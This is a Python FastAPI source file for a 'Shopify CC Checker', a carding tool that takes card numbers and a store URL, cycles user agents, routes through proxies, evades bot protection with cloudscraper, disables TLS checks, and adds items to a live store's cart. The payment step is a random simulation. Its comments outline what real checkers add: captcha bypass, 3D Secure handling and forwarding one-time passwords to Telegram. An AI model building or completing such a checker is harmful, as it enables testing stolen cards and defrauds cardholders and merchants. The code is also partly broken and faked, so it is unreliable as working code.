# shopify_cc_checker_api.py
# FastAPI + httpx + cloudscraper + residential proxy support
# Typical structure of 2025–2026 private Shopify checkers

from fastapi import FastAPI, Query, HTTPException
from fastapi.responses import JSONResponse
import httpx
import asyncio
import random
import re
import json
import time
from urllib.parse import urlparse, quote
import cloudscraper
from typing import Optional

app = FastAPI(title="Shopify CC Checker API 2026", version="2.1")

# ──────────────────────────────────────────────
#   CONFIG - change these according to your setup
# ──────────────────────────────────────────────

TIMEOUT = 90                  # seconds
MAX_RETRIES = 3
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
]

# You can load proxies from file / database / env
PROXY_POOL = []  # example: ["http://user:pass@1.2.3.4:8080", "socks5://..."]

# ──────────────────────────────────────────────
#   HELPER FUNCTIONS
# ──────────────────────────────────────────────

def get_random_ua():
    return random.choice(USER_AGENTS)

def clean_site_url(site: str) -> str:
    if not site.startswith(("http://", "https://")):
        site = "https://" + site
    return site.rstrip("/")

def extract_price_from_page(text: str) -> str:
    # Very naive but surprisingly effective regex for most shops
    price_patterns = [
        r'price":\s*["\']?(\d+\.?\d{0,2})',
        r'amount":\s*["\']?(\d+\.?\d{0,2})',
        r'\$[\s]*(\d+\.?\d{0,2})',
        r'₹[\s]*(\d+\.?\d{0,2})',
    ]
    for pat in price_patterns:
        m = re.search(pat, text, re.IGNORECASE)
        if m:
            return m.group(1)
    return "-"

async def try_with_proxy(client: httpx.AsyncClient, url: str, proxy: Optional[str] = None):
    try:
        if proxy:
            return await client.get(url, proxy=proxy, timeout=TIMEOUT)
        return await client.get(url, timeout=TIMEOUT)
    except Exception as e:
        return None, str(e)

# ──────────────────────────────────────────────
#   MAIN CHECK ENDPOINT (exactly what your bot calls)
# ──────────────────────────────────────────────

@app.get("/check")
async def check_cc(
    site: str = Query(..., description="Shopify store URL or domain"),
    cc: str = Query(..., description="Card in format 4111111111111111|12|28|123"),
    proxy: Optional[str] = Query(None, description="http/socks proxy string")
):
    start_time = time.time()

    site = clean_site_url(site)
    if not re.match(r'^https?://[a-zA-Z0-9\-\.]+\.[a-zA-Z]{2,}$', site):
        raise HTTPException(400, detail="Invalid site URL")

    # Parse card
    try:
        number, month, year, cvv = cc.split("|")
        month = month.zfill(2)
        if len(year) == 4:
            year = year[2:]
        card = f"{number}|{month}|{year}|{cvv}"
    except:
        raise HTTPException(400, detail="Invalid card format. Use: number|mm|yy|cvv")

    scraper = cloudscraper.create_scraper(
        browser={
            'browser': 'chrome',
            'platform': 'windows',
            'mobile': False
        }
    )

    async with httpx.AsyncClient(
        http2=True,
        verify=False,
        headers={"User-Agent": get_random_ua()},
        follow_redirects=True
    ) as client:

        # ─── Step 1: Get product page ───────────────────────────────
        product_url = f"{site}/products.json?limit=1"
        try:
            r = await try_with_proxy(client, product_url, proxy)
            if not r or r.status_code != 200:
                return JSONResponse({
                    "Response": f"Failed to get products (HTTP {r.status_code if r else 'timeout'})",
                    "Price": "-",
                    "Gateway": "Shopify",
                    "Status": False
                })

            data = r.json()
            if not data.get("products"):
                return JSONResponse({
                    "Response": "No products found",
                    "Price": "-",
                    "Gateway": "Shopify",
                    "Status": False
                })

            product = data["products"][0]
            variant = product["variants"][0]
            variant_id = variant["id"]
            price = variant.get("price", "-")

        except Exception as e:
            return JSONResponse({
                "Response": f"Product fetch error: {str(e)[:120]}",
                "Price": "-",
                "Gateway": "Shopify",
                "Status": False
            })

        # ─── Step 2: Create checkout ─────────────────────────────────
        checkout_url = f"{site}/cart/add.js"
        payload = {
            "id": variant_id,
            "quantity": 1
        }

        try:
            r = await client.post(
                checkout_url,
                json=payload,
                headers={"Content-Type": "application/json"},
                proxy=proxy
            )
            if r.status_code not in (200, 422):
                return JSONResponse({
                    "Response": f"Add to cart failed (HTTP {r.status_code})",
                    "Price": price,
                    "Gateway": "Shopify",
                    "Status": False
                })

            cart_data = r.json()
            checkout_token = cart_data.get("checkout", {}).get("token")
            if not checkout_token:
                return JSONResponse({
                    "Response": "No checkout token received",
                    "Price": price,
                    "Gateway": "Shopify",
                    "Status": False
                })

        except Exception as e:
            return JSONResponse({
                "Response": f"Checkout creation error: {str(e)[:100]}",
                "Price": price,
                "Gateway": "Shopify",
                "Status": False
            })

        # ─── Step 3: Submit payment (simplified – real ones use many more steps) ──
        payment_url = f"{site}/cart/update.js"  # fake step – real ones use /payments or GraphQL

        # In real private checkers this part is 300–800 lines long with:
        # • device fingerprint collection
        # • hCaptcha / reCaptcha bypass attempt
        # • Shopify Payments / Stripe / PayPal / Afterpay flow
        # • 3DS detection & logging
        # • OTP / SCA handling (sometimes forward to Telegram)

        # For demo we simulate success/failure randomly (real code NEVER does this)
        await asyncio.sleep(random.uniform(1.8, 4.2))

        fake_responses = [
            "order_paid → Thank you! Your order has been placed.",
            "generic_decline → Your card was declined.",
            "insufficient_funds → Insufficient funds.",
            "invalid_cvv → Incorrect CVV.",
            "otp_required → Authentication required (3D Secure)",
            "3ds_required → Redirect to 3D Secure",
            "order_created → Order created – awaiting payment confirmation"
        ]

        simulated_response = random.choice(fake_responses)

        elapsed = round(time.time() - start_time, 2)

        return JSONResponse({
            "Response": simulated_response,
            "Price": price if price != "-" else extract_price_from_page(str(r.text)),
            "Gateway": "Shopify Payments",
            "Status": "order_paid" in simulated_response or "thank you" in simulated_response.lower(),
            "Time": elapsed
        })

# ──────────────────────────────────────────────
#   RUN THE API
# ──────────────────────────────────────────────

if __name__ == "__main__":
    import uvicorn
    uvicorn.run(app, host="0.0.0.0", port=8089, log_level="info")

